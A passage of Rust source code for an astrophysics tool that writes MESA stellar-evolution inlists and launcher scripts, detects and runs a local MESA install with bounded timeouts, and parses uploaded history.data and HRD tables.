&star_job
  create_pre_main_sequence_model = .true.
  save_model_when_terminate = .true.
  save_model_filename = '{safe_name}_final.mod'
  pgstar_flag = .false.
/ ! end of star_job namelist

&eos
  ! Default MESA r24.08+ EOS (FreeEOS / OPAL / HELM / Skye)
/ ! end of eos namelist

&kap
  Zbase = {z:.6}
  kap_file_prefix = 'a09'
  kap_lowT_prefix = 'lowT_fa05_a09p'
/ ! end of kap namelist

&controls
  ! Initial stellar parameters
  initial_mass = {mass:.4}
  initial_z = {z:.6}
  initial_y = {y:.6}

  ! Mixing length theory & convective boundaries
  mixing_length_alpha = {alpha:.3}
  use_Ledoux_criterion = .true.
  overshoot_scheme(1) = 'exponential'
  overshoot_zone_type(1) = 'any'
  overshoot_zone_loc(1) = 'core'
  overshoot_bdy_loc(1) = 'top'
  overshoot_f(1) = {fov:.4}
  overshoot_f0(1) = {f0:.4}

  ! Mass-loss wind prescription ({wind_label})
  cool_wind_RGB_scheme = '{cool_rgb}'
  cool_wind_AGB_scheme = '{cool_agb}'
  hot_wind_scheme = '{hot_wind}'
  Reimers_scaling_factor = {reimers_eta:.3}
  Blocker_scaling_factor = {blocker_eta:.3}
  Dutch_scaling_factor = {dutch_eta:.3}

  ! Output cadence for history.data & Kippenhahn profiles
  history_interval = 1
  profile_interval = 25
  max_num_profile_models = 80
  log_directory = 'LOGS_{safe_name}'
/ ! end of controls namelist
"#,
        safe_name = safe_name,
        z = cfg.metallicity_z,
        mass = cfg.initial_mass_msun,
        y = cfg.initial_y,
        alpha = cfg.mixing_length_alpha,
        fov = cfg.overshoot_f_ov,
        f0 = f0,
        wind_label = cfg.wind_scheme.label(),
        cool_rgb = cool_rgb,
        cool_agb = cool_agb,
        hot_wind = hot_wind,
        reimers_eta = reimers_eta,
        blocker_eta = blocker_eta,
        dutch_eta = dutch_eta,
    )
}

/// Generate a reproducible `run_mesa.sh` launcher + `py_mesa_reader` analysis snippet.
pub fn generate_mesa_run_script(cfg: &MesaResolvedConfig) -> String {
    let safe_name = sanitize_mesa_identifier(&cfg.project_name, "halosight_mesa_run");
    format!(
        r#"#!/usr/bin/env bash
# Reproducible MESA 1D Stellar Evolution launcher
# Generated by HaloSight MESA Studio (Paxton et al. 2011, 2019)
set -euo pipefail

PROJECT_NAME="{safe_name}"

if [[ -z "${{MESA_DIR:-}}" ]]; then
  echo "Error: MESA_DIR is not set. Install MESA SDK + MESA first:" >&2
  echo "  https://docs.mesastar.org/en/latest/installation.html" >&2
  exit 1
fi

if [[ ! -d "$PROJECT_NAME" ]]; then
  cp -r "$MESA_DIR/star/work" "$PROJECT_NAME"
fi

cp inlist_project "$PROJECT_NAME/inlist_project"
cd "$PROJECT_NAME"

export OMP_NUM_THREADS="${{OMP_NUM_THREADS:-4}}"
./clean
./mk
./rn

# Optional: inspect history.data with py_mesa_reader
if python3 -c "import mesa_reader" >/dev/null 2>&1; then
  python3 - <<'PY'
import mesa_reader as mr
h = mr.MesaData("LOGS_{safe_name}/history.data")
print(f"Models: {{len(h.model_number)}}, Final Age: {{h.star_age[-1]/1e6:.2f}} Myr, Final Mass: {{h.star_mass[-1]:.3f}} Msun")
PY
fi
"#,
        safe_name = safe_name
    )
}

// ---------------------------------------------------------------------------
// Safe Cached Local Bridge Probe (<= 3s timeout, kill+reap, ZERO raw paths)
// ---------------------------------------------------------------------------

#[derive(Debug, Deserialize)]
struct PyMesaProbeOut {
    mesa_reader: Option<String>,
}

/// Run a child command with a strict wall-clock timeout; kills and reaps the child on timeout.
fn run_command_with_timeout(
    program: &str,
    args: &[&str],
    timeout: Duration,
    isolate_managed: bool,
) -> Option<Vec<u8>> {
    let mut cmd = Command::new(program);
    cmd.args(args);
    if isolate_managed {
        for var in [
            "PYTHONPATH",
            "PYTHONHOME",
            "PYTHONSTARTUP",
            "PYTHONUSERBASE",
        ] {
            cmd.env_remove(var);
        }
        cmd.env("PYTHONNOUSERSITE", "1");
    }
    let output = crate::subprocess_probe::run_bounded_command_timeout(
        &mut cmd,
        timeout,
        crate::subprocess_probe::DEFAULT_PROBE_MAX_STDOUT_BYTES,
        0,
    )
    .ok()?;
    if !output.status.success() {
        return None;
    }
    Some(output.stdout)
}

fn probe_mesa_bridge_uncached(
    python_exe: Option<&str>,
    isolate_managed: bool,
    env_group: Option<&str>,
) -> MesaBridgeStatus {
    // 1. Check MESA_DIR existence and optional version_number without exposing the path.
    let (mesa_dir_configured, mesa_version) = match std::env::var("MESA_DIR") {
        Ok(dir) if !dir.trim().is_empty() => {
            let p = Path::new(dir.trim());
            if p.is_dir() {
                let ver_path = p.join("data").join("version_number");
                let ver = std::fs::read_to_string(ver_path)
                    .ok()
                    .and_then(|s| sanitize_version_string(&s));
                (true, ver)
            } else {
                (false, None)
            }
        }
        _ => (false, None),
    };

    // 2. Check python + py_mesa_reader (`mesa_reader`) with <= 3s timeout; never emit sys.executable.
    const PROBE_PY: &str = r#"import importlib.metadata as md, importlib.util as iu, json
ver = None
if iu.find_spec("mesa_reader") is not None:
    try:
        ver = md.version("mesa-reader")
    except Exception:
        try:
            ver = md.version("mesa_reader")
        except Exception:
            ver = "installed"
print(json.dumps({"mesa_reader": ver}))"#;

    let py_bin = python_exe.unwrap_or("python3");
    let py_args: &[&str] = if isolate_managed {
        &["-I", "-c", PROBE_PY]
    } else {
        &["-c", PROBE_PY]
    };
    let py_out = run_command_with_timeout(py_bin, py_args, PROBE_TIMEOUT, isolate_managed);
    let (python_available, py_mesa_reader_version) = match py_out {
        Some(bytes) => {
            let parsed = serde_json::from_slice::<PyMesaProbeOut>(&bytes).ok();
            let ver = parsed
                .and_then(|o| o.mesa_reader)
                .and_then(|v| sanitize_version_string(&v));
            (true, ver)
        }
        None => (false, None),
    };

    let py_mesa_reader_available = py_mesa_reader_version.is_some();
    // Only report external_bridge_ready when py_mesa_reader can actually execute uploaded history.data.
    // $MESA_DIR alone is detected for exported inlist_project / run_mesa.sh execution.
    let external_bridge_ready = py_mesa_reader_available;
    let active_mode = if py_mesa_reader_available && mesa_dir_configured {
        "Analytical Preview + Upstream py_mesa_reader (Local MESA detected)".to_string()
    } else if py_mesa_reader_available {
        "Analytical Preview + Upstream py_mesa_reader (history.data)".to_string()
    } else if mesa_dir_configured {
        "Analytical Preview (Local MESA detected for exported inlist)".to_string()
    } else {
        "Analytical Preview".to_string()
    };

    MesaBridgeStatus {
        toolkit_id: "mesa".to_string(),
        native_engine: "cgs-core::mesa_toolkit (Analytical Preview)".to_string(),
        native_available: true,
        mesa_dir_configured,
        mesa_version,
        python_available,
        py_mesa_reader_available,
        py_mesa_reader_version,
        external_bridge_ready,
        active_mode,
        install_hint: "Install HaloSight managed 'dyn' env (mesa-reader) or: pip install mesa-reader && export MESA_DIR=/path/to/mesa".to_string(),
        env_group: env_group.map(str::to_string),
    }
}

/// Detect local MESA / `py_mesa_reader` availability using a specific Python interpreter
/// (e.g. from HaloSight's managed `dyn` uv env) with a bounded 3-second subprocess timeout.
pub fn detect_mesa_bridge_with_python(
    python_exe: Option<&str>,
    isolate_managed: bool,
    env_group: Option<&str>,
) -> MesaBridgeStatus {
    if python_exe.is_none() && !isolate_managed && env_group.is_none() {
        return detect_mesa_bridge();
    }
    probe_mesa_bridge_uncached(python_exe, isolate_managed, env_group)
}

/// Detect local MESA / `py_mesa_reader` availability with a 60-second in-process cache
/// and a bounded 3-second subprocess timeout.
pub fn detect_mesa_bridge() -> MesaBridgeStatus {
    let mesa_key = std::env::var_os("MESA_DIR");
    let lock = MESA_BRIDGE_CACHE.get_or_init(|| Mutex::new(None));
    {
        let guard = match lock.lock() {
            Ok(g) => g,
            Err(poisoned) => poisoned.into_inner(),
        };
        if let Some((ref cached_key, ts, ref cached)) = *guard {
            if *cached_key == mesa_key && ts.elapsed() < BRIDGE_CACHE_TTL {
                return cached.clone();
            }
        }
    }
    let fresh = probe_mesa_bridge_uncached(None, true, None);
    let mut guard = match lock.lock() {
        Ok(g) => g,
        Err(poisoned) => poisoned.into_inner(),
    };
    *guard = Some((mesa_key, Instant::now(), fresh.clone()));
    fresh
}

/// Default bounded wall-clock timeout for local MESA execution.
pub const LOCAL_MESA_TIMEOUT: Duration = Duration::from_secs(30);
const LOCAL_MESA_MAX_STDOUT_BYTES: usize = 512 * 1024;
const LOCAL_MESA_MAX_STDERR_BYTES: usize = 64 * 1024;

/// Resolve a validated local `MESA_DIR` directory from the environment (without exposing its path).
pub fn resolve_mesa_dir() -> Option<std::path::PathBuf> {
    let raw = std::env::var("MESA_DIR").ok()?;
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return None;
    }
    let p = std::path::PathBuf::from(trimmed);
    p.is_dir().then_some(p)
}

/// Resolve a pre-built executable MESA runner (`star` or `rn`) inside `mesa_dir`.
pub fn resolve_mesa_executable(mesa_dir: &Path) -> Option<std::path::PathBuf> {
    let candidates = [
        mesa_dir.join("star").join("work").join("star"),
        mesa_dir.join("star").join("work").join("rn"),
        mesa_dir.join("bin").join("star"),
    ];
    candidates
        .into_iter()
        .find(|p| crate::subprocess_probe::is_executable_file(p))
}

/// Execute a locally installed MESA binary under `mesa_dir` in an isolated temp workspace
/// on the sanitized `inlist_project`, with bounded wall-clock timeout and real `history.data`
/// parsing via [`parse_mesa_upload_native`].
pub fn execute_local_mesa_binary(
    mesa_dir: &Path,
    res: &mut MesaToolkitResult,
    timeout: Duration,
) -> Result<(), String> {
    let exe = resolve_mesa_executable(mesa_dir).ok_or_else(|| {
        let msg = "MESA_DIR is configured, but no executable pre-built star/rn runner was found under $MESA_DIR/star/work or $MESA_DIR/bin; showing Analytical Preview.".to_string();
        res.upstream_note = Some(msg.clone());
        msg
    })?;
    let bin_label = crate::subprocess_probe::path_free_binary_label(&exe, "star");
    let mesa_ver = std::fs::read_to_string(mesa_dir.join("data").join("version_number"))
        .ok()
        .and_then(|s| sanitize_version_string(&s))
        .unwrap_or_else(|| "local".to_string());

    let tmp_dir = crate::subprocess_probe::IsolatedTempDir::create("halosight_mesa_run")
        .map_err(|e| format!("Could not create isolated temp workspace for local MESA ({e})"))?;

    let safe_name = sanitize_mesa_identifier(&res.config.project_name, "halosight_mesa_run");
    let logs_named = tmp_dir.path().join(format!("LOGS_{safe_name}"));
    let logs_default = tmp_dir.path().join("LOGS");
    let _ = std::fs::create_dir_all(&logs_named);
    let _ = std::fs::create_dir_all(&logs_default);

    // Write sanitized inlist_project and canonical MESA root `inlist`
    let safe_inlist = res.inlist_project.replace('\0', "");
    std::fs::write(tmp_dir.path().join("inlist_project"), &safe_inlist)
        .map_err(|e| format!("Could not write inlist_project in temp workspace ({e})"))?;
    let root_inlist = "\
&star_job
    read_extra_star_job_inlist(1) = .true.
    extra_star_job_inlist_name(1) = 'inlist_project'
/
&eos
    read_extra_eos_inlist(1) = .true.
    extra_eos_inlist_name(1) = 'inlist_project'
/
&kap
    read_extra_kap_inlist(1) = .true.
    extra_kap_inlist_name(1) = 'inlist_project'
/
&controls
    read_extra_controls_inlist(1) = .true.
    extra_controls_inlist_name(1) = 'inlist_project'
/
";
    std::fs::write(tmp_dir.path().join("inlist"), root_inlist)
        .map_err(|e| format!("Could not write MESA root inlist in temp workspace ({e})"))?;

    let mut cmd = Command::new(&exe);
    cmd.current_dir(tmp_dir.path())
        .env("MESA_DIR", mesa_dir)
        .env("OMP_NUM_THREADS", "2");

    let output = crate::subprocess_probe::run_bounded_command_timeout(
        &mut cmd,
        timeout,
        LOCAL_MESA_MAX_STDOUT_BYTES,
        LOCAL_MESA_MAX_STDERR_BYTES,
    )
    .map_err(|err| match err {
        crate::subprocess_probe::BoundedProbeError::Timeout => {
            let msg = format!(
                "Local MESA runner ('{bin_label}') timed out after {} s; showing Analytical Preview.",
                timeout.as_secs()
            );
            res.upstream_note = Some(msg.clone());
            msg
        }
        crate::subprocess_probe::BoundedProbeError::Spawn(e) => {
            let msg = format!(
                "Failed to spawn local MESA runner ('{bin_label}'): {e}; showing Analytical Preview."
            );
            res.upstream_note = Some(msg.clone());
            msg
        }
        crate::subprocess_probe::BoundedProbeError::Io(e) => {
            let msg = format!(
                "I/O error while reading local MESA runner ('{bin_label}') output: {e}; showing Analytical Preview."
            );
            res.upstream_note = Some(msg.clone());
            msg
        }
    })?;

    if !output.status.success() {
        let code = output
            .status
            .code()
            .map(|c| c.to_string())
            .unwrap_or_else(|| "signal".to_string());
        let msg = format!(
            "Local MESA runner ('{bin_label}') exited with status {code}; showing Analytical Preview."
        );
        res.upstream_note = Some(msg.clone());
        return Err(msg);
    }

    let history_candidates = [
        logs_named.join("history.data"),
        logs_default.join("history.data"),
        tmp_dir.path().join("history.data"),
    ];
    let history_content = history_candidates
        .iter()
        .find_map(|p| std::fs::read_to_string(p).ok())
        .ok_or_else(|| {
            let msg = format!(
                "Local MESA runner ('{bin_label}') exited 0 without producing history.data; showing Analytical Preview."
            );
            res.upstream_note = Some(msg.clone());
            msg
        })?;

    let parsed = parse_mesa_upload_native("history.data", &history_content).map_err(|e| {
        let msg = format!(
            "Local MESA runner ('{bin_label}') produced unparseable history.data ({e}); showing Analytical Preview."
        );
        res.upstream_note = Some(msg.clone());
        msg
    })?;

    let track = parsed.track;
    if track.is_empty() {
        let msg = format!(
            "Local MESA runner ('{bin_label}') history.data contained 0 track rows; showing Analytical Preview."
        );
        res.upstream_note = Some(msg.clone());
        return Err(msg);
    }

    if let Some(last) = track.last() {
        res.summary.total_lifetime_myr = last.age_yr / 1.0e6;
        res.summary.final_mass_msun = last.mass_msun;
        res.summary.total_mass_lost_msun = (res.config.initial_mass_msun - last.mass_msun).max(0.0);
    }
    res.summary.peak_log_l = track
        .iter()
        .map(|p| p.log_l_lsun)
        .fold(f64::NEG_INFINITY, f64::max);
    res.summary.max_log_tc_k = track
        .iter()
        .map(|p| p.log_tc_k)
        .fold(f64::NEG_INFINITY, f64::max);
    res.summary.max_log_rhoc_cgs = track
        .iter()
        .map(|p| p.log_rhoc_cgs)
        .fold(f64::NEG_INFINITY, f64::max);

    let n_models = track.len();
    res.track = track;
    res.engine_mode = "upstream".to_string();
    res.engine_label = format!("Upstream MESA ({mesa_ver})");
    res.upstream_executed = true;
    res.upstream_note = Some(format!(
        "Executed real local MESA runner ('{bin_label}', version {mesa_ver}) on inlist_project in an isolated temp workspace and parsed {n_models} history.data models."
    ));
    Ok(())
}

// ---------------------------------------------------------------------------
// Native MESA history.data & Observed HRD CSV/TSV Upload Parser
// ---------------------------------------------------------------------------

/// Classify evolutionary phase heuristically from a MESA `history.data` row.
#[allow(clippy::too_many_arguments)]
fn classify_mesa_history_phase(
    idx: usize,
    center_h1: f64,
    center_he4: f64,
    log_teff: f64,
    log_l: f64,
    log_tc: f64,
    mass_msun: f64,
    he_core_m: f64,
) -> MesaPhase {
    if idx == 0 && center_h1 > 0.55 {
        return MesaPhase::Zams;
    }
    if log_tc >= 9.0 {
        return MesaPhase::CoreCollapse;
    }
    if center_h1 > 1.0e-4 {
        return MesaPhase::MainSequence;
    }
    if mass_msun < 1.45 && log_teff > 4.0 && log_l < 2.5 && center_he4 < 0.05 {
        return MesaPhase::WhiteDwarf;
    }
    if mass_msun >= 8.0 && log_teff >= 4.35 && he_core_m > 0.0 && mass_msun <= he_core_m * 1.25 {
        return MesaPhase::WolfRayet;
    }
    if center_he4 > 1.0e-4 {
        if log_tc >= 7.95 {
            return MesaPhase::CoreHeBurn;
        }
        if log_teff > 3.72 {
            return MesaPhase::Subgiant;
        }
        return if mass_msun >= 8.0 {
            MesaPhase::Supergiant
        } else {
            MesaPhase::Rgb
        };
    }
    if mass_msun >= 8.0 {
        MesaPhase::Supergiant
    } else if log_teff > 4.1 {
        MesaPhase::WhiteDwarf
    } else {
        MesaPhase::Agb
    }
}

/// Build a [`MesaSummary`] and [`MesaPhaseMarker`] list from a parsed `MesaTrackPoint` sequence.
pub fn summarize_mesa_track(track: &[MesaTrackPoint], metallicity_z: f64) -> (MesaSummary, Vec<MesaPhaseMarker>) {
    let first = &track[0];
    let last = &track[track.len() - 1];
    let m0 = first.mass_msun.max(0.1);
    let z = finite_clamp(metallicity_z, 1.0e-4, 0.04, Z_SUN_ASPLUND09);
    let feh_dex = (z * INV_Z_SUN_ASPLUND09).log10();

    let mut peak_log_l = f64::NEG_INFINITY;
    let mut max_log_r = f64::NEG_INFINITY;
    let mut max_conv_core_m = 0.0_f64;
    let mut max_log_tc_k = f64::NEG_INFINITY;
    let mut max_log_rhoc_cgs = f64::NEG_INFINITY;
    let mut idx_tams: Option<usize> = None;
    let mut idx_peak_l = 0usize;

    for (i, pt) in track.iter().enumerate() {
        if pt.log_l_lsun > peak_log_l {
            peak_log_l = pt.log_l_lsun;
            idx_peak_l = i;
        }
        if pt.log_r_rsun > max_log_r {
            max_log_r = pt.log_r_rsun;
        }
        if pt.conv_core_top_msun > max_conv_core_m {
            max_conv_core_m = pt.conv_core_top_msun;
        }
        if pt.log_tc_k > max_log_tc_k {
            max_log_tc_k = pt.log_tc_k;
        }
        if pt.log_rhoc_cgs > max_log_rhoc_cgs {
            max_log_rhoc_cgs = pt.log_rhoc_cgs;
        }
        if idx_tams.is_none() && i > 0 && pt.center_h1 <= 1.0e-3 && first.center_h1 > 0.1 {
            idx_tams = Some(i);
        }
    }

    let ms_lifetime_myr = idx_tams
        .map(|i| track[i].age_yr * INV_1E6)
        .unwrap_or(last.age_yr * INV_1E6);
    let total_lifetime_myr = last.age_yr * INV_1E6;
    let zams_teff_k = 10.0_f64.powf(first.log_teff_k);
    let (_, remnant_label) = expected_remnant_mass_msun(m0, z);

    let make_marker = |id: &str, label: &str, idx: usize| -> MesaPhaseMarker {
        let pt = &track[idx.min(track.len() - 1)];
        MesaPhaseMarker {
            id: id.to_string(),
            label: label.to_string(),
            step_index: idx.min(track.len() - 1),
            age_yr: pt.age_yr,
            mass_msun: pt.mass_msun,
            log_l_lsun: pt.log_l_lsun,
            log_teff_k: pt.log_teff_k,
            log_tc_k: pt.log_tc_k,
            log_rhoc_cgs: pt.log_rhoc_cgs,
        }
    };

    let mut markers = vec![make_marker("start", "Start", 0)];
    if let Some(ti) = idx_tams {
        markers.push(make_marker("tams", "TAMS", ti));
    }
    if idx_peak_l > 0 && idx_peak_l + 1 < track.len() {
        markers.push(make_marker("peak_l", "Peak L", idx_peak_l));
    }
    markers.push(make_marker("end", "Final Model", track.len() - 1));

    let summary = MesaSummary {
        zams_log_l: first.log_l_lsun,
        zams_log_teff: first.log_teff_k,
        zams_radius_rsun: 10.0_f64.powf(first.log_r_rsun),
        ms_lifetime_myr,
        total_lifetime_myr,
        peak_log_l,
        max_radius_rsun: 10.0_f64.powf(max_log_r),
        final_mass_msun: last.mass_msun,
        total_mass_lost_msun: (m0 - last.mass_msun).max(0.0),
        max_conv_core_frac: (max_conv_core_m / m0).clamp(0.0, 1.0),
        max_log_tc_k,
        max_log_rhoc_cgs,
        remnant_type: remnant_label.to_string(),
        spectral_type_zams: spectral_type_from_teff(zams_teff_k).to_string(),
        feh_dex,
    };

    (summary, markers)
}

/// Detect whether text looks like a MESA `history.data` / `profile*.data` file.
pub fn looks_like_mesa_history_data(content: &str) -> bool {
    for line in content.lines().take(12) {
        let lower = line.to_ascii_lowercase();
        if (lower.contains("model_number") && (lower.contains("star_age") || lower.contains("log_l") || lower.contains("log_teff")))
            || (lower.contains("star_mass") && lower.contains("log_teff"))
        {
            return true;
        }
    }
    false
}

/// Parse an uploaded MESA `history.data` or CSV/TSV observed HRD table in pure Rust.
///
/// For `history.data`, servers should prefer invoking `scripts/upstream_mesa_worker.py`
/// (real `py_mesa_reader` / `mesa_reader.MesaData`) when available and fall back to this
/// native parser only when `mesa_reader` is absent.
pub fn parse_mesa_upload_native(filename: &str, content: &str) -> Result<MesaUploadResult, String> {
    let trimmed = content.trim();
    if trimmed.is_empty() {
        return Err("Uploaded file is empty.".to_string());
    }

    if looks_like_mesa_history_data(trimmed) {
        return parse_mesa_history_text(filename, trimmed);
    }
    parse_hrd_csv_targets(filename, trimmed)
}

fn parse_mesa_history_text(filename: &str, content: &str) -> Result<MesaUploadResult, String> {
    let lines: Vec<&str> = content.lines().collect();
    // Locate the column header line (typically line 6 in standard MESA history.data, or first line containing model_number/log_L/log_Teff)
    let mut header_idx: Option<usize> = None;
    for (idx, line) in lines.iter().enumerate().take(16) {
        let cols: Vec<&str> = line.split_whitespace().collect();
        if cols.len() >= 2
            && cols.iter().any(|c| {
                matches!(
                    c.to_ascii_lowercase().as_str(),
                    "model_number" | "star_age" | "log_l" | "log_teff" | "star_mass"
                )
            })
        {
            // Ensure this isn't the MESA global header row (line 2: version_number compiler ...)
            let is_global_header = cols.iter().any(|c| c.eq_ignore_ascii_case("version_number"));
            if !is_global_header {
                header_idx = Some(idx);
                break;
            }
        }
    }

    let h_idx = header_idx.ok_or_else(|| {
        "Could not locate MESA history.data column headers (expected model_number, star_age, log_L, log_Teff).".to_string()
    })?;

    let columns: Vec<String> = lines[h_idx]
        .split_whitespace()
        .map(|s| s.to_string())
        .collect();
    let col_idx = |names: &[&str]| -> Option<usize> {
        for name in names {
            if let Some(pos) = columns.iter().position(|c| c.eq_ignore_ascii_case(name)) {
                return Some(pos);
            }
        }
        None
    };

    let i_model = col_idx(&["model_number"]);
    let i_age = col_idx(&["star_age", "age"]);
    let i_mass = col_idx(&["star_mass", "mass"]);
    let i_he_core = col_idx(&["he_core_mass"]);
    let i_co_core = col_idx(&["c_core_mass", "co_core_mass"]);
    let i_log_l = col_idx(&["log_L", "log_l_lsun"]);
    let i_log_teff = col_idx(&["log_Teff", "log_teff_k"]);
    let i_log_r = col_idx(&["log_R", "log_r_rsun"]);
    let i_log_g = col_idx(&["log_g", "log_g_cgs"]);
    let i_log_tc = col_idx(&["log_center_T", "log_tc_k"]);
    let i_log_rhoc = col_idx(&["log_center_Rho", "log_rhoc_cgs"]);
    let i_ch1 = col_idx(&["center_h1"]);
    let i_che4 = col_idx(&["center_he4"]);
    let i_cc12 = col_idx(&["center_c12"]);
    let i_mdot = col_idx(&["log_abs_mdot", "log_mdot_msun_yr"]);
    let i_ccore = col_idx(&["mass_conv_core", "conv_core_top_msun"]);
    let i_cenv = col_idx(&["conv_mx1_bot", "conv_env_bot_msun"]);
    let i_eps = col_idx(&["max_eps_nuc", "log_eps_nuc_max"]);

    if i_log_l.is_none() || i_log_teff.is_none() {
        return Err(
            "MESA history.data must include at least 'log_L' and 'log_Teff' columns.".to_string(),
        );
    }

    let mut raw_rows: Vec<MesaTrackPoint> = Vec::new();
    for (row_num, line) in lines.iter().skip(h_idx + 1).enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let parts: Vec<&str> = trimmed.split_whitespace().collect();
        if parts.len() < 2 {
            continue;
        }
        let get_f64 = |opt_i: Option<usize>| -> Option<f64> {
            let idx = opt_i?;
            parts.get(idx)?.parse::<f64>().ok().filter(|v| v.is_finite())
        };
        let Some(log_l) = get_f64(i_log_l) else {
            continue;
        };
        let Some(log_teff) = get_f64(i_log_teff) else {
            continue;
        };
        let model_number = get_f64(i_model)
            .map(|v| v.max(1.0).round() as usize)
            .unwrap_or(row_num + 1);
        let age_yr = get_f64(i_age).unwrap_or(row_num as f64 * 1e6).max(0.0);
        let mass_msun = get_f64(i_mass).unwrap_or(1.0).clamp(0.1, 300.0);
        let log_r = get_f64(i_log_r).unwrap_or(0.5 * (log_l - 4.0 * (log_teff - LOG_T_EFF_SUN)));
        let log_g = get_f64(i_log_g).unwrap_or_else(|| surface_gravity_log_g(mass_msun, log_r));
        let log_tc = get_f64(i_log_tc).unwrap_or(7.2);
        let log_rhoc = get_f64(i_log_rhoc).unwrap_or(2.0);
        let center_h1 = get_f64(i_ch1).unwrap_or(0.0).clamp(0.0, 1.0);
        let center_he4 = get_f64(i_che4).unwrap_or(0.0).clamp(0.0, 1.0);
        let center_c12 = get_f64(i_cc12).unwrap_or(0.0).clamp(0.0, 1.0);
        let he_core_m = get_f64(i_he_core).unwrap_or(0.0).clamp(0.0, mass_msun);
        let co_core_m = get_f64(i_co_core).unwrap_or(0.0).clamp(0.0, he_core_m);
        let conv_core_m = get_f64(i_ccore).unwrap_or(0.0).clamp(0.0, mass_msun);
        let conv_env_bot_m = get_f64(i_cenv)
            .map(|v| {
                if v <= 1.0 && mass_msun > 1.05 {
                    (v * mass_msun).clamp(conv_core_m, mass_msun)
                } else {
                    v.clamp(conv_core_m, mass_msun)
                }
            })
            .unwrap_or(mass_msun);
        let log_mdot = get_f64(i_mdot).unwrap_or(-20.0);
        let log_eps_nuc_max = get_f64(i_eps).unwrap_or(0.0);

        let phase = classify_mesa_history_phase(
            raw_rows.len(),
            center_h1,
            center_he4,
            log_teff,
            log_l,
            log_tc,
            mass_msun,
            he_core_m,
        );

        raw_rows.push(MesaTrackPoint {
            model_number,
            age_yr,
            log_age_yr: age_yr.max(1.0).log10(),
            phase,
            mass_msun,
            he_core_mass_msun: he_core_m,
            co_core_mass_msun: co_core_m,
            log_l_lsun: log_l,
            log_teff_k: log_teff,
            log_r_rsun: log_r,
            log_g_cgs: log_g,
            log_tc_k: log_tc,
            log_rhoc_cgs: log_rhoc,
            center_h1,
            center_he4,
            center_c12,
            log_mdot_msun_yr: log_mdot,
            conv_core_top_msun: conv_core_m,
            overshoot_top_msun: conv_core_m,
            conv_env_bot_msun: conv_env_bot_m,
            h_burn_bot_msun: 0.0,
            h_burn_top_msun: 0.0,
            he_burn_bot_msun: 0.0,
            he_burn_top_msun: 0.0,
            log_eps_nuc_max,
        });
    }

    if raw_rows.is_empty() {
        return Err("No valid numeric model rows found in MESA history.data.".to_string());
    }

    // Downsample very long history files cleanly to <= 1200 points while keeping first & last
    let track = if raw_rows.len() > 1200 {
        let step = (raw_rows.len() as f64) / 1199.0;
        let mut sampled = Vec::with_capacity(1200);
        for k in 0..1199 {
            let idx = ((k as f64) * step).floor() as usize;
            sampled.push(raw_rows[idx.min(raw_rows.len() - 1)].clone());
        }
        sampled.push(raw_rows[raw_rows.len() - 1].clone());
        sampled
    } else {
        raw_rows
    };

    let (summary, markers) = summarize_mesa_track(&track, Z_SUN_ASPLUND09);
    Ok(MesaUploadResult {
        kind: "mesa_history".to_string(),
        engine_mode: "native_history_parser".to_string(),
        engine_label: "Native history.data Parser (install dyn env for py_mesa_reader)".to_string(),
        upstream_version: None,
        filename: filename.to_string(),
        columns,
        track,
        markers,
        summary: Some(summary),
        targets: Vec::new(),
    })
}

fn parse_hrd_csv_targets(filename: &str, content: &str) -> Result<MesaUploadResult, String> {
    let mut non_empty = content
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'));

    let header_line = non_empty
        .next()
        .ok_or_else(|| "No header row found in uploaded HRD table.".to_string())?;
    let delim = if header_line.contains(',') {
        ','
    } else if header_line.contains('\t') {
        '\t'
    } else {
        ' '
    };
    let split_row = |line: &str| -> Vec<String> {
        if delim == ' ' {
            line.split_whitespace().map(|s| s.trim_matches('"').to_string()).collect()
        } else {
            line.split(delim).map(|s| s.trim().trim_matches('"').to_string()).collect()
        }
    };

    let headers = split_row(header_line);
    let lower_headers: Vec<String> = headers.iter().map(|h| h.to_ascii_lowercase()).collect();
    let find_col = |candidates: &[&str]| -> Option<usize> {
        for cand in candidates {
            if let Some(pos) = lower_headers.iter().position(|h| h == cand) {
                return Some(pos);
            }
        }
        None
    };

    let i_log_teff = find_col(&["log_teff", "log_teff_k", "logteff", "logt"]);
    let i_teff = find_col(&["teff", "teff_k", "t_eff"]);
    let i_log_l = find_col(&["log_l", "log_l_lsun", "logl"]);
    let i_l = find_col(&["l", "l_lsun", "luminosity"]);
    let i_log_g = find_col(&["log_g", "logg", "log_g_cgs"]);
    let i_age = find_col(&["age_yr", "star_age", "age"]);
    let i_age_myr = find_col(&["age_myr"]);
    let i_label = find_col(&["label", "name", "star", "id", "target"]);

    if (i_log_teff.is_none() && i_teff.is_none()) || (i_log_l.is_none() && i_l.is_none()) {
        return Err(
            "CSV/TSV HRD table must include Teff (log_Teff or Teff) and luminosity (log_L or L) columns."
                .to_string(),
        );
    }

    let mut targets = Vec::new();
    for (idx, line) in non_empty.enumerate() {
        let cols = split_row(line);
        let get_f64 = |opt_i: Option<usize>| -> Option<f64> {
            let pos = opt_i?;
            cols.get(pos)?.parse::<f64>().ok().filter(|v| v.is_finite())
        };
        let log_teff_k = match get_f64(i_log_teff) {
            Some(v) => v,
            None => match get_f64(i_teff) {
                Some(t) if t > 0.0 => t.log10(),
                _ => continue,
            },
        };
        let log_l_lsun = match get_f64(i_log_l) {
            Some(v) => v,
            None => match get_f64(i_l) {
                Some(l) if l > 0.0 => l.log10(),
                _ => continue,
            },
        };
        let log_g_cgs = get_f64(i_log_g);
        let age_yr = get_f64(i_age).or_else(|| get_f64(i_age_myr).map(|m| m * 1.0e6));
        let label = i_label
            .and_then(|pos| cols.get(pos))
            .map(|s| s.trim())
            .filter(|s| !s.is_empty())
            .map(|s| s.chars().take(32).collect())
            .unwrap_or_else(|| format!("Star {}", idx + 1));

        targets.push(MesaHrdTarget {
            label,
            log_teff_k,
            log_l_lsun,
            log_g_cgs,
            age_yr,
        });
        if targets.len() >= 500 {
            break;
        }
    }

    if targets.is_empty() {
        return Err("No valid numeric HRD rows found in uploaded CSV/TSV.".to_string());
    }

    Ok(MesaUploadResult {
        kind: "hrd_targets".to_string(),
        engine_mode: "csv_hrd_parser".to_string(),
        engine_label: "Observed HRD Target Table (CSV/TSV)".to_string(),
        upstream_version: None,
        filename: filename.to_string(),
        columns: headers,
        track: Vec::new(),
        markers: Vec::new(),
        summary: None,
        targets,
    })
}

// ---------------------------------------------------------------------------
// Unit Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
